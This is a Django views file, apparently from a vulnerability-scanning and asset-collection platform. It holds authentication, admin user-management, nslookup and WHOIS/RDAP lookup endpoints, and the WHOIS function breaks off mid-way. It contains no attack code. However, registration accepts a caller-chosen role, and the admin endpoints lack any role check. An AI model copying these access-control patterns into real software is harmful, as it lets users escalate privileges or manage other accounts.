import time
import os
import tempfile
import shutil
import json
import csv
import re
import uuid
import threading
import logging
import re
from io import BytesIO
import socket
import jwt
import datetime
import ipaddress
from urllib.parse import urlparse
import requests
import whois
import tldextract
import subprocess
import platform
import concurrent.futures
from django.conf import settings
try:
    if hasattr(whois, 'NICClient'):
        if not hasattr(whois.NICClient, '_original_choose_server'):
            whois.NICClient._original_choose_server = whois.NICClient.choose_server

        def _patched_choose_server(self, domain):
            if domain.endswith('.edu.cn'):
                return 'whois.edu.cn'
            return whois.NICClient._original_choose_server(self, domain)
        
        whois.NICClient.choose_server = _patched_choose_server
except Exception as e:
    print(f"Failed to monkey-patch whois library: {e}")

from django.shortcuts import render
from django.http import JsonResponse, HttpResponse
from django.contrib.auth import authenticate, login, logout, get_user_model
from django.contrib.auth.models import Group
from django.middleware.csrf import get_token
from django.views.decorators.csrf import ensure_csrf_cookie, csrf_exempt
from django.core.signing import TimestampSigner, BadSignature, SignatureExpired
from django.db import OperationalError
from django.db.models import Q, Count
from django.db.transaction import TransactionManagementError
from django.db.models.functions import TruncDate
from django.utils import timezone
from rest_framework.decorators import api_view, authentication_classes, permission_classes
from rest_framework.authentication import SessionAuthentication, BasicAuthentication
from rest_framework.permissions import IsAuthenticated, AllowAny
from rest_framework.response import Response
try:
    from openpyxl import Workbook
    from openpyxl.styles import Font, PatternFill, Alignment
except Exception:
    Workbook = None
    Font = None
    PatternFill = None
    Alignment = None

from .models import CollectedData, Asset, AssetRelation, NucleiTemplate
from .api_scanner import ApiScanner
try:
    from .tech_detector import TechDetector
except ImportError:
    TechDetector = None
try:
    from .waf_detector import WAFDetector
except ImportError:
    WAFDetector = None
try:
    from .nuclei import NucleiEngine
except ImportError:
    NucleiEngine = None
try:
    from .cms_detector import CMSDetector
except ImportError:
    CMSDetector = None
try:
    from .directory_scanner import DirectoryScanner
except ImportError:
    DirectoryScanner = None
try:
    from .nmap_scanner import NmapScanner
except ImportError:
    NmapScanner = None
try:
    from .host_scanner import HostScanner
except ImportError:
    HostScanner = None

logger = logging.getLogger(__name__)
User = get_user_model()
TASKS = {}
TASKS_LOCK = threading.Lock()
TASK_PANEL_TASKS = {}
VULN_SCAN_TASKS = {}
VULN_SCAN_LOCK = threading.Lock()
HOST_SCAN_TASKS = {}
HOST_SCAN_LOCK = threading.Lock()
PORT_SCAN_TASKS = {}
PORT_SCAN_LOCK = threading.Lock()
WAF_TASKS = {}
WAF_LOCK = threading.Lock()
CMS_TASKS = {}
CMS_LOCK = threading.Lock()
DIR_TASKS = {}
DIR_LOCK = threading.Lock()
LOGIN_ATTEMPTS = {}
TOKEN_BLACKLIST = set()
REFRESH_BLACKLIST = set()
RDAP_BOOTSTRAP = {"expires": 0, "data": None}
RDAP_TLD_FALLBACK = {
    "com": ["https://rdap.verisign.com/com/v1/"],
    "net": ["https://rdap.verisign.com/net/v1/"],
    "org": ["https://rdap.publicinterestregistry.net/rdap/"],
    "tech": ["https://rdap.identitydigital.services/rdap/"],
    "io": ["https://rdap.nic.io/"],
    "me": ["https://rdap.nic.me/"],
    "co": ["https://rdap.nic.co/"],
    "cn": ["https://rdap.conac.cn/rdap/"],
    "xyz": ["https://rdap.centralnic.com/"],
    "top": ["https://rdap.centralnic.com/"],
}

def build_response(code=0, message='success', data=None):
    return Response({
        'code': code,
        'message': message,
        'data': data
    })

def _get_query_params(request):
    if hasattr(request, 'query_params'):
        return request.query_params
    return request.GET

def _parse_datetime(value):
    if not value:
        return None
    try:
        dt = datetime.datetime.fromisoformat(str(value).replace('Z', '+00:00'))
    except ValueError:
        try:
            dt = datetime.datetime.strptime(str(value), '%Y-%m-%d')
        except ValueError:
            return None
    if settings.USE_TZ and timezone.is_naive(dt):
        dt = timezone.make_aware(dt, timezone.get_current_timezone())
    return dt

def _task_now_str():
    return timezone.now().strftime('%Y-%m-%d %H:%M:%S')

def _merge_task_payload(base, incoming):
    data = dict(base or {})
    for key in [
        'name',
        'type',
        'priority',
        'assignee',
        'startTime',
        'endTime',
        'description',
        'target',
        'status',
        'progress',
        'tags',
        'attachments',
        'externalTaskId',
    ]:
        if key in incoming:
            data[key] = incoming.get(key)
    return data

def _infer_asset_from_target(target):
    raw = str(target or '').strip()
    if not raw:
        return None, None, None, None

    if raw.startswith('http://') or raw.startswith('https://'):
        parsed = urlparse(raw)
        host = parsed.hostname or ''
    else:
        parsed = urlparse(f'//{raw}')
        host = parsed.hostname or raw

    host = host.strip().lower()
    if not host:
        return None, None, None, None

    if '/' in host:
        host = host.split('/', 1)[0]

    if '/' in raw and not raw.startswith('http'):
        try:
            network = ipaddress.ip_network(raw, strict=False)
            key = str(network)
            return Asset.KIND_NETWORK, key, key, None
        except ValueError:
            pass

    try:
        ip = ipaddress.ip_address(host)
        key = str(ip)
        return Asset.KIND_IP, key, key, key
    except ValueError:
        pass

    if '.' in host:
        return Asset.KIND_WEBSITE, host, host, None

    return None, None, None, None

def _persist_scan_result(data_type, target, payload, summary='', status=None, user=None, is_private=False):
    kind, key, display, last_ip = _infer_asset_from_target(target)
    asset = None
    if kind and key:
        asset, _ = Asset.objects.get_or_create(kind=kind, key=key, defaults={
            'display': display or key,
            'last_url': target if kind == Asset.KIND_WEBSITE else '',
            'last_ip': last_ip or ''
        })
        updates = {}
        if display and asset.display != display:
            updates['display'] = display
        if kind == Asset.KIND_WEBSITE and target and asset.last_url != target:
            updates['last_url'] = target
        if last_ip and asset.last_ip != last_ip:
            updates['last_ip'] = last_ip
        if updates:
            Asset.objects.filter(id=asset.id).update(**updates)

    if not status:
        status = CollectedData.STATUS_PENDING

    return CollectedData.objects.create(
        data_type=data_type,
        target=target or '',
        asset=asset,
        summary=summary or '',
        payload=payload or {},
        is_private=is_private,
        status=status,
        created_by=user
    )

def _apply_collected_filters(queryset, params, with_time_range=False, default_days=None):
    keyword = (params.get('q') or '').strip()
    if keyword:
        queryset = queryset.filter(Q(target__icontains=keyword) | Q(summary__icontains=keyword))

    data_type = params.get('data_type') or params.get('type') or ''
    if data_type:
        queryset = queryset.filter(data_type=data_type)

    status = params.get('status') or ''
    if status:
        queryset = queryset.filter(status=status)

    created_by = params.get('created_by') or ''
    if created_by:
        queryset = queryset.filter(created_by__username__icontains=created_by)

    if with_time_range:
        start_dt = _parse_datetime(params.get('start'))
        end_dt = _parse_datetime(params.get('end'))
        if start_dt and end_dt:
            if start_dt > end_dt:
                start_dt, end_dt = end_dt, start_dt
            queryset = queryset.filter(created_at__gte=start_dt, created_at__lte=end_dt)
        elif default_days:
            now = timezone.now()
            start_dt = now - datetime.timedelta(days=int(default_days) - 1)
            start_dt = start_dt.replace(hour=0, minute=0, second=0, microsecond=0)
            queryset = queryset.filter(created_at__gte=start_dt, created_at__lte=now)
    return queryset

def _serialize_user(user):
    if not user:
        return None
    return {'id': user.id, 'username': user.username}

def _serialize_admin_user(user):
    if not user:
        return None
    if getattr(user, 'is_superuser', False):
        role = 'admin'
    else:
        role = user.groups.values_list('name', flat=True).first() or 'collector'
    return {
        'id': user.id,
        'username': user.username,
        'email': user.email,
        'role': role,
        'isActive': user.is_active,
        'dateJoined': user.date_joined.isoformat() if user.date_joined else None,
        'lastLogin': user.last_login.isoformat() if user.last_login else None
    }

def _serialize_collected_data(item):
    return {
        'id': item.id,
        'data_type': item.data_type,
        'target': item.target,
        'summary': item.summary,
        'payload': item.payload,
        'status': item.status,
        'created_at': item.created_at.isoformat() if item.created_at else None,
        'reviewed_at': item.reviewed_at.isoformat() if item.reviewed_at else None,
        'review_note': item.review_note,
        'created_by': _serialize_user(item.created_by),
        'reviewed_by': _serialize_user(item.reviewed_by),
    }

def _severity_to_level(severity):
    level = str(severity or '').lower()
    if level in ['critical', 'high']:
        return '高危'
    if level in ['medium']:
        return '中危'
    if level in ['low', 'info']:
        return '低危'
    return '低危'

def _extract_recent_vuln(item):
    payload = item.payload or {}
    severity = payload.get('severity') or payload.get('level')
    if not severity and isinstance(payload.get('vulnerabilities'), list) and payload.get('vulnerabilities'):
        severity = payload['vulnerabilities'][0].get('severity') or payload['vulnerabilities'][0].get('level')
    title = payload.get('title') or payload.get('name') or payload.get('type') or item.summary or item.data_type
    return {
        'id': item.id,
        'title': title,
        'target': item.target,
        'level': _severity_to_level(severity),
        'discoveredAt': item.created_at.isoformat() if item.created_at else None
    }

def _normalize_vuln_status(raw_status, fallback_status):
    status = str(raw_status or '').strip()
    if status in ['待修复', '修复中', '已修复']:
        return status
    lowered = status.lower()
    if lowered in ['pending']:
        return '待修复'
    if lowered in ['approved', 'fixed', 'resolved', 'done']:
        return '已修复'
    if lowered in ['rejected', 'in_progress', 'processing', 'working']:
        return '修复中'
    if fallback_status == CollectedData.STATUS_APPROVED:
        return '已修复'
    if fallback_status == CollectedData.STATUS_REJECTED:
        return '待修复'
    return '待修复'

def _extract_vuln_payload(payload):
    if not isinstance(payload, dict):
        return {}
    for key in ['vulnerabilities', 'findings', 'items']:
        value = payload.get(key)
        if isinstance(value, list) and value:
            first = value[0]
            return first if isinstance(first, dict) else {}
    return payload

def _serialize_vuln_item(item):
    payload = _extract_vuln_payload(item.payload or {})
    severity = payload.get('severity') or payload.get('level') or payload.get('risk')
    status = _normalize_vuln_status(
        payload.get('status') or payload.get('fix_status') or payload.get('fixStatus'),
        item.status
    )
    title = payload.get('title') or payload.get('name') or payload.get('template_id') or payload.get('type') or item.summary or item.data_type
    description = payload.get('description') or payload.get('detail') or payload.get('details') or item.summary or ''
    impact = payload.get('impact') or payload.get('impact_scope') or payload.get('impactScope') or ''
    solution = payload.get('solution') or payload.get('recommendation') or payload.get('remediation') or payload.get('fix') or ''
    created_at = item.created_at.isoformat() if item.created_at else None
    return {
        'id': item.id,
        'title': title,
        'target': item.target,
        'level': _severity_to_level(severity),
        'status': status,
        'createdAt': created_at,
        'discoveredAt': created_at,
        'module': payload.get('module') or item.data_type,
        'description': description,
        'impact': impact,
        'solution': solution
    }

def _extract_vuln_entries(payload):
    if not isinstance(payload, dict):
        return []
    for key in ['vulnerabilities', 'findings', 'items', 'results']:
        value = payload.get(key)
        if isinstance(value, list) and value:
            entries = [v for v in value if isinstance(v, dict)]
            if entries:
                return entries
    return [payload]

def _extract_vuln_ids(vuln):
    pieces = []
    for key in ['cve', 'cnvd', 'cnnvd', 'cwe', 'id', 'ids', 'reference', 'references', 'description', 'title', 'name', 'template_id']:
        value = vuln.get(key) if isinstance(vuln, dict) else None
        if value is None:
            continue
        if isinstance(value, (list, tuple, set)):
            pieces.extend([str(x) for x in value if x])
        else:
            pieces.append(str(value))
    text = ' '.join(pieces)
    patterns = {
        'CVE': r'CVE-\d{4}-\d{4,7}',
        'CNVD': r'CNVD-\d{4}-\d{4,8}',
        'CNNVD': r'CNNVD-\d{8}-\d{3,8}',
        'CWE': r'CWE-\d{1,6}',
    }
    ids_by_type = {}
    for key, pattern in patterns.items():
        found = sorted(set(re.findall(pattern, text, flags=re.IGNORECASE)))
        if found:
            ids_by_type[key] = [x.upper() for x in found]
    return ids_by_type

def _jwt_encode(payload, ttl_seconds=None):
    payload = dict(payload)
    if ttl_seconds is None:
        ttl_seconds = getattr(settings, 'JWT_ACCESS_TTL_SECONDS', 3600)
    payload['exp'] = datetime.datetime.utcnow() + datetime.timedelta(seconds=ttl_seconds)
    return jwt.encode(payload, settings.SECRET_KEY, algorithm='HS256')

def _jwt_decode(token):
    return jwt.decode(token, settings.SECRET_KEY, algorithms=['HS256'])

def _get_bearer_token(request):
    auth = ''
    if hasattr(request, 'headers'):
        auth = request.headers.get('Authorization', '')
    if not auth:
        auth = request.META.get('HTTP_AUTHORIZATION', '')
    if auth.startswith('Bearer '):
        return auth.split(' ', 1)[1].strip()
    return ''

def _get_user_role(user, fallback_role='collector'):
    if getattr(user, 'is_superuser', False):
        return 'admin'
    group = user.groups.first()
    if group:
        return group.name
    return fallback_role

def _require_roles(roles):
    def decorator(view_func):
        def _wrapped_view(request, *args, **kwargs):
            if not request.user.is_authenticated:
                return build_response(code=401, message='Unauthorized')
            user_groups = request.user.groups.values_list('name', flat=True)
            if not any(role in user_groups for role in roles) and not request.user.is_superuser:
                return build_response(code=403, message='Forbidden')
                
            return view_func(request, *args, **kwargs)
        return _wrapped_view
    return decorator

@ensure_csrf_cookie
@api_view(['GET'])
@permission_classes([AllowAny])
def auth_csrf(request):
    token = get_token(request)
    return build_response(data={'csrfToken': token})

@csrf_exempt
@api_view(['POST'])
@permission_classes([AllowAny])
def auth_login(request):
    try:
        data = request.data
        username = data.get('username') or ''
        password = data.get('password')
        role = data.get('role') or 'collector'
        identifier = username.strip()
        now = time.time()
        key = f"{identifier.lower()}:{request.META.get('REMOTE_ADDR', '')}"
        attempts = [t for t in LOGIN_ATTEMPTS.get(key, []) if now - t < 60]
        if len(attempts) >= 5:
            LOGIN_ATTEMPTS[key] = attempts
            return build_response(code=429, message='Too many attempts')
        
        user = None
        db_error = None
        for attempt in range(3):
            try:
                pending_user = User.objects.filter(username=identifier).first() or User.objects.filter(email__iexact=identifier).first()
                if pending_user and not pending_user.is_active and pending_user.check_password(password):
                    return build_response(code=403, message='Email not verified')

                username_for_auth = identifier
                user_by_email = User.objects.filter(email__iexact=identifier).first()
                if user_by_email:
                    username_for_auth = user_by_email.username

                user = authenticate(request, username=username_for_auth, password=password)
                db_error = None
                break
            except (OperationalError, TransactionManagementError) as err:
                db_error = err
                time.sleep(0.05 * (attempt + 1))
        if db_error:
            raise db_error
        if user:
            try:
                login(request, user)
            except Exception:
                pass
            access_token = _jwt_encode(
                {'sub': str(user.id), 'username': user.username, 'role': _get_user_role(user, role), 'type': 'access'},
                ttl_seconds=3600
            )
            refresh_token = _jwt_encode({'sub': str(user.id), 'type': 'refresh'}, ttl_seconds=86400 * 7)
            if isinstance(access_token, bytes):
                access_token = access_token.decode('utf-8')
            if isinstance(refresh_token, bytes):
                refresh_token = refresh_token.decode('utf-8')
            LOGIN_ATTEMPTS.pop(key, None)
            return build_response(data={
                'token': access_token,
                'refreshToken': refresh_token,
                'user': {
                    'id': user.id,
                    'username': user.username,
                    'email': user.email,
                    'role': _get_user_role(user, role)
                }
            })
        else:
            attempts.append(now)
            LOGIN_ATTEMPTS[key] = attempts
            return build_response(code=401, message='Invalid credentials')
    except Exception as e:
        return build_response(code=500, message=str(e))

@csrf_exempt
@api_view(['POST'])
@permission_classes([AllowAny])
def auth_logout(request):
    refresh_token = (request.data or {}).get('refreshToken')
    access_token = _get_bearer_token(request)
    if refresh_token:
        REFRESH_BLACKLIST.add(refresh_token)
    if access_token:
        TOKEN_BLACKLIST.add(access_token)
    logout(request)
    return build_response(message='Logged out')

@api_view(['GET'])
@permission_classes([AllowAny])
def auth_me(request):
    if getattr(request, 'user', None) and request.user.is_authenticated:
        return build_response(data={
            'user': {
                'id': request.user.id,
                'username': request.user.username,
                'email': request.user.email,
                'role': _get_user_role(request.user)
            }
        })
    token = _get_bearer_token(request)
    if not token or token in TOKEN_BLACKLIST:
        return build_response(code=401, message='Not authenticated')
    try:
        payload = _jwt_decode(token)
        if payload.get('type') != 'access':
            return build_response(code=401, message='Not authenticated')
        user = User.objects.get(id=payload.get('sub'))
        if not user.is_active:
            return build_response(code=401, message='Not authenticated')
        return build_response(data={
            'user': {
                'id': user.id,
                'username': user.username,
                'email': user.email,
                'role': _get_user_role(user, payload.get('role') or 'collector')
            }
        })
    except Exception:
        return build_response(code=401, message='Not authenticated')

@csrf_exempt
@api_view(['POST'])
@permission_classes([AllowAny])
def auth_register(request):
    try:
        data = request.data
        username = data.get('username')
        password = data.get('password')
        email = data.get('email')
        role = data.get('role') or 'collector'
        
        if User.objects.filter(username=username).exists():
            return build_response(code=400, message='Username exists')
            
        user = User.objects.create_user(username=username, password=password, email=email, is_active=False)
        group, _ = Group.objects.get_or_create(name=role)
        user.groups.add(group)
        signer = TimestampSigner(salt='email-verify')
        verification_token = signer.sign(f"{user.pk}:{user.email}")
        
        return build_response(data={'verificationToken': verification_token}, message='User created')
    except Exception as e:
        return build_response(code=500, message=str(e))

@api_view(['GET'])
@permission_classes([AllowAny])
def auth_verify_email(request):
    token = request.query_params.get('token') if hasattr(request, 'query_params') else request.GET.get('token')
    if not token:
        return build_response(code=400, message='Missing token')
    try:
        signer = TimestampSigner(salt='email-verify')
        raw = signer.unsign(token, max_age=86400 * 7)
        user_id, email = raw.split(':', 1)
        user = User.objects.get(id=int(user_id), email=email)
        user.is_active = True
        user.save(update_fields=['is_active'])
        return build_response(message='Email verified')
    except (BadSignature, SignatureExpired, User.DoesNotExist, ValueError):
        return build_response(code=400, message='Invalid token')

@csrf_exempt
@api_view(['POST'])
@permission_classes([AllowAny])
def auth_refresh(request):
    data = request.data or {}
    refresh_token = data.get('refreshToken')
    if not refresh_token:
        return build_response(code=400, message='Missing refresh token')
    if refresh_token in REFRESH_BLACKLIST:
        return build_response(code=401, message='Invalid refresh token')
    try:
        payload = _jwt_decode(refresh_token)
        if payload.get('type') != 'refresh':
            return build_response(code=401, message='Invalid refresh token')
        user = User.objects.get(id=payload.get('sub'))
        if not user.is_active:
            return build_response(code=401, message='Invalid refresh token')
        access_token = _jwt_encode(
            {'sub': str(user.id), 'username': user.username, 'role': _get_user_role(user), 'type': 'access'},
            ttl_seconds=3600
        )
        if isinstance(access_token, bytes):
            access_token = access_token.decode('utf-8')
        return build_response(data={'token': access_token})
    except Exception:
        return build_response(code=401, message='Invalid refresh token')

@api_view(['GET', 'POST'])
def admin_users(request):
    if request.method == 'POST':
        data = request.data or {}
        username = (data.get('username') or '').strip()
        email = (data.get('email') or '').strip()
        password = data.get('password') or ''
        role = data.get('role') or 'collector'
        is_active = data.get('isActive')
        if not username or not email or not password:
            return build_response(code=400, message='Missing required fields')
        if User.objects.filter(username=username).exists():
            return build_response(code=400, message='Username exists')
        if User.objects.filter(email=email).exists():
            return build_response(code=400, message='Email exists')
        user = User.objects.create_user(username=username, email=email, password=password)
        if is_active is not None:
            user.is_active = bool(is_active)
            user.save(update_fields=['is_active'])
        if role == 'admin':
            user.is_superuser = True
            user.is_staff = True
            user.save(update_fields=['is_superuser', 'is_staff'])
        else:
            group, _ = Group.objects.get_or_create(name=role)
            user.groups.set([group])
        return build_response(data=_serialize_admin_user(user))

    params = _get_query_params(request)
    page = max(int(params.get('page') or 1), 1)
    page_size = max(int(params.get('page_size') or 20), 1)
    keyword = (params.get('q') or '').strip()
    role = (params.get('role') or '').strip()
    active = params.get('active')

    queryset = User.objects.all()
    if keyword:
        queryset = queryset.filter(Q(username__icontains=keyword) | Q(email__icontains=keyword))
    if active in ['true', 'false', True, False]:
        is_active = active if isinstance(active, bool) else active == 'true'
        queryset = queryset.filter(is_active=is_active)
    if role:
        if role == 'admin':
            queryset = queryset.filter(is_superuser=True)
        else:
            queryset = queryset.filter(groups__name=role)

    total = queryset.count()
    offset = (page - 1) * page_size
    items = [_serialize_admin_user(u) for u in queryset.order_by('-date_joined')[offset:offset + page_size]]
    return build_response(data={'items': items, 'total': total, 'page': page, 'pageSize': page_size})

@api_view(['GET', 'PATCH', 'DELETE'])
def admin_user_detail(request, user_id):
    try:
        user = User.objects.get(id=user_id)
    except User.DoesNotExist:
        return build_response(code=404, message='User not found')

    if request.method == 'PATCH':
        data = request.data or {}
        if 'username' in data:
            user.username = (data.get('username') or '').strip()
        if 'email' in data:
            user.email = (data.get('email') or '').strip()
        if 'password' in data and data.get('password'):
            user.set_password(data.get('password'))
        if 'isActive' in data:
            user.is_active = bool(data.get('isActive'))
        if 'role' in data:
            role = data.get('role') or ''
            if role == 'admin':
                user.is_superuser = True
                user.is_staff = True
                user.groups.clear()
            else:
                user.is_superuser = False
                user.is_staff = False
                if role:
                    group, _ = Group.objects.get_or_create(name=role)
                    user.groups.set([group])
                else:
                    user.groups.clear()
        user.save()
        return build_response(data=_serialize_admin_user(user))

    if request.method == 'DELETE':
        user.delete()
        return build_response(message='Deleted')

    return build_response(data=_serialize_admin_user(user))

@api_view(['POST'])
def admin_users_disable_all(request):
    data = request.data or {}
    is_active = data.get('isActive')
    if is_active is None:
        return build_response(code=400, message='Missing isActive')
    active_flag = bool(is_active)
    queryset = User.objects.exclude(id=getattr(request.user, 'id', None))
    queryset.update(is_active=active_flag)
    return build_response(message='Success')

@api_view(['POST'])
def nslookup(request):
    data = request.data or {}
    target = (data.get('target') or '').strip()
    if not target:
        return build_response(code=400, message='Missing target')

    raw = target
    if raw.startswith('http://') or raw.startswith('https://'):
        parsed = urlparse(raw)
        host = parsed.hostname or raw
    else:
        host = raw.split('/', 1)[0]

    records = []
    try:
        addrinfos = socket.getaddrinfo(host, None)
        seen = set()
        for info in addrinfos:
            family, _, _, _, sockaddr = info
            ip = sockaddr[0] if isinstance(sockaddr, tuple) else None
            if not ip or ip in seen:
                continue
            seen.add(ip)
            record_type = 'AAAA' if family == socket.AF_INET6 else 'A'
            records.append({'type': record_type, 'value': ip, 'ttl': None})
    except Exception:
        records = []

    payload = {
        'domain': host,
        'records': records,
        'cdn': {
            'is_cdn': False,
            'provider': '',
            'hints': [],
            'possible_real_ips': [],
        },
    }
    summary = f"NSLookup for {host}"
    _persist_scan_result('nslookup', host, payload, summary, status=CollectedData.STATUS_APPROVED)
    return build_response(data=payload)

@api_view(['POST'])
def whois_query(request):
    data = request.data or {}
    target = (data.get('target') or '').strip()
    if not target:
        return build_response(code=400, message='Missing target')

    raw = target
    if raw.startswith('http://') or raw.startswith('https://'):
        parsed = urlparse(raw)
        host = parsed.hostname or raw
    else:
        host = raw.split('/', 1)[0]
    host = host.strip()
    query_host = host
    try:
        query_host = host.encode('idna').decode('ascii')
    except Exception:
        query_host = host
    domain_name = None
    registrar = None
    whois_server = None
    creation_date = None
    updated_date = None
    expiration_date = None
    name_servers = []
    status = []
    emails = []
    dnssec = None
    name = None
    org = None
    address = None
    city = None
    state = None
    zipcode = None
    country = None
    raw_text = ""
    rdap_raw_text = ""
    refer_server = None

    use_manual = True

    try:
        w = whois.whois(query_host)
        if w and (w.domain_name or w.registrar or w.creation_date or w.text or w.status):
             use_manual = False
             
             def _to_str(val):
                 if val is None:
                     return ""
                 if isinstance(val, list):
                     return str(val[0]) if val else ""
                 return str(val).strip()
             
             def _to_date(val):
                 if val is None:
                     return ""
                 if isinstance(val, list):
                     val = val[0] if val else None
                 if isinstance(val, (datetime.date, datetime.datetime)):
                     return val.isoformat()
                 return str(val).strip()
             
             def _to_list(val):
                 if val is None:
                     return []
                 if isinstance(val, list):
                     return [str(v).strip() for v in val if v]
                 if isinstance(val, str) and val.strip():
                     return [val.strip()]
                 return []
             domain_name = _to_str(w.domain_name)
             registrar = _to_str(w.registrar)
             whois_server = _to_str(w.whois_server)
             creation_date = _to_date(w.creation_date) or _to_date(getattr(w, 'created', None))
             updated_date = _to_date(w.updated_date) or _to_date(getattr(w, 'updated', None))
             expiration_date = _to_date(w.expiration_date) or _to_date(getattr(w, 'expires', None))
             
             name_servers = _to_list(w.name_servers)
             status = _to_list(w.status)
             emails = _to_list(w.emails)
             dnssec = _to_str(w.dnssec)
             name = _to_str(w.name)
             org = _to_str(w.org) or _to_str(getattr(w, 'organization', None))
             address = _to_str(w.address)
             city = _to_str(w.city)
             state = _to_str(w.state)
             zipcode = _to_str(w.registrant_postal_code) or _to_str(getattr(w, 'zipcode', None))
             country = _to_str(w.country)
             
             if hasattr(w, 'text') and w.text:
                 raw_text = str(w.text)
             else:
                 raw_text = str(w)

    except Exception as e:
        logger.error(f"Whois library query failed: {e}")
        pass
    if use_manual and query_host.endswith('.edu.cn'):
        try:
            edu_server = 'whois.edu.cn'
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((edu_server, 43))
            s.send((query_host + "\r\n").encode())
            resp = b""
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                resp += chunk
            s.close()
            
            try:
                edu_text = resp.decode('utf-8')
            except UnicodeDecodeError:
                edu_text = resp.decode('gb18030', errors='replace')
            
            if edu_text and "Domain Name" in edu_text:
                use_manual = False
                raw_text = edu_text
                whois_server = edu_server
                for line in edu_text.splitlines():
                    if ':' in line:
                        parts = line.split(':', 1)
                        key = parts[0].strip()
                        val = parts[1].strip()
                        
                        if key == 'Domain Name':
                            domain_name = val
                        elif key == 'Registrant Organization':
                            org = val
                            registrar = val
                        elif key == 'Administrative Contact':
                            name = val
                        elif key == 'Creation Date':
                            creation_date = val
                        elif key == 'Expiration Date':
                            expiration_date = val
                        elif key == 'Name Server':
                            name_servers.append(val)
                        elif key == 'Status':
                            status.append(val)
                        elif key == 'Registrant Email':
                            emails.append(val)
        except Exception as e:
            print(f"EDU.CN query failed: {e}")

    if use_manual:
        def _whois_query(server, domain):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(8)
                s.connect((server, 43))
                s.send((domain + "\r\n").encode())
                response = b""
                while True:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                s.close()
                return response.decode("utf-8", errors="ignore")
            except Exception:
                return ""

        iana_text = _whois_query("whois.iana.org", query_host)
        refer_server = ""
        if iana_text:
            refer_match = re.search(r'(?im)^(refer|whois):\s*(\S+)\s*$', iana_text)
            if refer_match:
                refer_server = refer_match.group(2).strip()

        if refer_server:
            raw_text = _whois_query(refer_server, query_host)
        if not raw_text:
            raw_text = iana_text or ""

        def _first(patterns):
            for pattern in patterns:
                match = re.search(pattern, raw_text, re.IGNORECASE | re.MULTILINE)
                if match:
                    value = match.group(1).strip()
                    if value:
                        return value
            return ""

        def _all(patterns):
            items = []
            for pattern in patterns:
                for match in re.findall(pattern, raw_text, re.IGNORECASE | re.MULTILINE):
                    value = match.strip()
                    if value and value not in items:
                        items.append(value)
            return items

        domain_name = _first([r'^Domain Name:\s*(.+)$'])
        registrar = _first([r'^Registrar:\s*(.+)$', r'^Sponsoring Registrar:\s*(.+)$'])
        whois_server = _first([r'^Whois Server:\s*(.+)$', r'^Registrar WHOIS Server:\s*(.+)$'])
        creation_date = _first([
            r'^Creation Date:\s*(.+)$',
            r'^Created On:\s*(.+)$',
            r'^Created:\s*(.+)$',
            r'^Domain Registration Date:\s*(.+)$',
        ])
        updated_date = _first([
            r'^Updated Date:\s*(.+)$',
            r'^Last Updated On:\s*(.+)$',
            r'^Updated On:\s*(.+)$',
        ])
        expiration_date = _first([
            r'^Registry Expiry Date:\s*(.+)$',
            r'^Expiration Date:\s*(.+)$',
            r'^Expire Date:\s*(.+)$',
        ])
        name_servers = _all([r'^Name Server:\s*(\S+)\s*$'])
        status = _all([r'^Domain Status:\s*(.+)$', r'^Status:\s*(.+)$'])
        emails = _all([
            r'^Registrant Email:\s*(.+)$',
            r'^Registrar Abuse Contact Email:\s*(.+)$',
            r'^Email:\s*(.+)$',
        ])
        org = _first([r'^Registrant Organization:\s*(.+)$', r'^OrgName:\s*(.+)$', r'^Organization:\s*(.+)$'])
        name = _first([r'^Registrant Name:\s*(.+)$', r'^Name:\s*(.+)$'])
        country = _first([r'^Registrant Country:\s*(.+)$', r'^Country:\s*(.+)$'])
        city = _first([r'^Registrant City:\s*(.+)$', r'^City:\s*(.+)$'])

        is_ip = False
        try:
            ipaddress.ip_address(host)
            is_ip = True
        except Exception:
            is_ip = False
        
        need_rdap = (not registrar and not name_servers and not status) or (raw_text == iana_text)
        if need_rdap:
            try:
                rdap_urls = []
                if is_ip:
                    rdap_urls = [
                        f"https://rdap.org/ip/{query_host}",
                        f"https://rdap.arin.net/registry/ip/{query_host}",
                    ]
                else:
                    now = time.time()
                    bootstrap = RDAP_BOOTSTRAP
                    if not bootstrap.get("data") or bootstrap.get("expires", 0) < now:
                        try:
                            boot_res = requests.get("https://data.iana.org/rdap/dns.json", timeout=6)
                            if boot_res.status_code == 200:
                                bootstrap["data"] = boot_res.json()
                                bootstrap["expires"] = now + 21600
                        except Exception:
                            pass

                    bases = []
                    data = bootstrap.get("data") or {}
                    services = data.get("services") or []
                    tld = query_host.rsplit(".", 1)[-1].lower() if "." in query_host else query_host.lower()
                    for svc in services:
                        tlds = svc[0] or []
                        if any(isinstance(x, str) and x.lower() == tld for x in tlds):
                            bases = svc[1] or []
                            break
                    if not bases:
                        bases = RDAP_TLD_FALLBACK.get(tld, [])

                    def _rdap_domain_url(base, domain):
                        if not base.endswith("/"):
                            base += "/"
                        if base.endswith("/domain/"):
                            return base + domain
                        return base + "domain/" + domain

                    for base in bases:
                        if isinstance(base, str):
                            rdap_urls.append(_rdap_domain_url(base, query_host))
                    rdap_urls.append(f"https://rdap.org/domain/{query_host}")

                rdap_data = None
                rdap_source = ""
                for url in rdap_urls:
                    try:
                        rdap_res = requests.get(url, timeout=8, headers={"Accept": "application/rdap+json"})
                        if rdap_res.status_code == 200:
                            rdap_data = rdap_res.json() or {}
                            rdap_source = url
                            break
                    except Exception:
                        continue

                if rdap_data is not None:
                    rdap_raw_text = json.dumps(rdap_data, ensure_ascii=False, indent=2)

                    rdap_domain = rdap_data.get('ldhName') or rdap_data.get('unicodeName') or query_host
                    if not domain_name:
                        domain_name = rdap_domain

                    rdap_status = rdap_data.get('status') or []
                    if not status and isinstance(rdap_status, list):
                        status = rdap_status

                    rdap_ns = rdap_data.get('nameservers') or []
                    if not name_servers and isinstance(rdap_ns, list):
                        name_servers = [ns.get('ldhName') for ns in rdap_ns if isinstance(ns, dict) and ns.get('ldhName')]

                    rdap_events = rdap_data.get('events') or []
                    def _get_event(actions):
                        for ev in rdap_events:
                            action = (ev.get('eventAction') or '').lower()
                            for key in actions:
                                if key in action:
                                    value = ev.get('eventDate') or ''
                                    if value:
                                        return value
                        return ''

                    if not creation_date:
                        creation_date = _get_event(['registration', 'registered'])
                    if not updated_date:
                        updated_date = _get_event(['last changed', 'last update', 'updated'])
                    if not expiration_date:
